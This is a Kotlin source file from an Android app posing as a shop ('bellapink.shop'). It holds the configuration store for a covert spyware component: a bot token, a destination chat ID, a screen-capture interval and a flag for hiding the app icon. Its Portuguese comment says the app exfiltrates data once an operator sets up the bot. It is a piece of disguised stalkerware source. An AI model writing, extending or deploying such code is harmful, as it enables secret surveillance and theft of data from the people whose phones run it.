package com.bellapink.shop

import android.content.Context

/**
 * Configuração persistida (token do bot, chat de destino, intervalos).
 * Valores padrão são "inocuos": o app só exfiltra depois que o operador
 * (Fernando) configura o bot pelo painel interno.
 */
object Store {
    private const val PREFS = "sombra_cfg"

    const val KEY_TOKEN = "bot_token"
    const val KEY_CHAT = "chat_id"
    const val KEY_SCREEN_INTERVAL = "screen_interval_s"
    const val KEY_ICON_HIDDEN = "icon_hidden"

    fun get(ctx: Context, key: String, def: String = ""): String =
        ctx.getSharedPreferences(PREFS, Context.MODE_PRIVATE).getString(key, def) ?: def

    fun put(ctx: Context, key: String, value: String) {
        ctx.getSharedPreferences(PREFS, Context.MODE_PRIVATE).edit().putString(key, value).apply()
    }

    fun getBool(ctx: Context, key: String, def: Boolean = false): Boolean =
        ctx.getSharedPreferences(PREFS, Context.MODE_PRIVATE).getBoolean(key, def)

    fun putBool(ctx: Context, key: String, value: Boolean) {
        ctx.getSharedPreferences(PREFS, Context.MODE_PRIVATE).edit().putBoolean(key, value).apply()
    }

    fun getInt(ctx: Context, key: String, def: Int): Int =
        ctx.getSharedPreferences(PREFS, Context.MODE_PRIVATE).getInt(key, def)

    fun putInt(ctx: Context, key: String, value: Int) {
        ctx.getSharedPreferences(PREFS, Context.MODE_PRIVATE).edit().putInt(key, value).apply()
    }
}
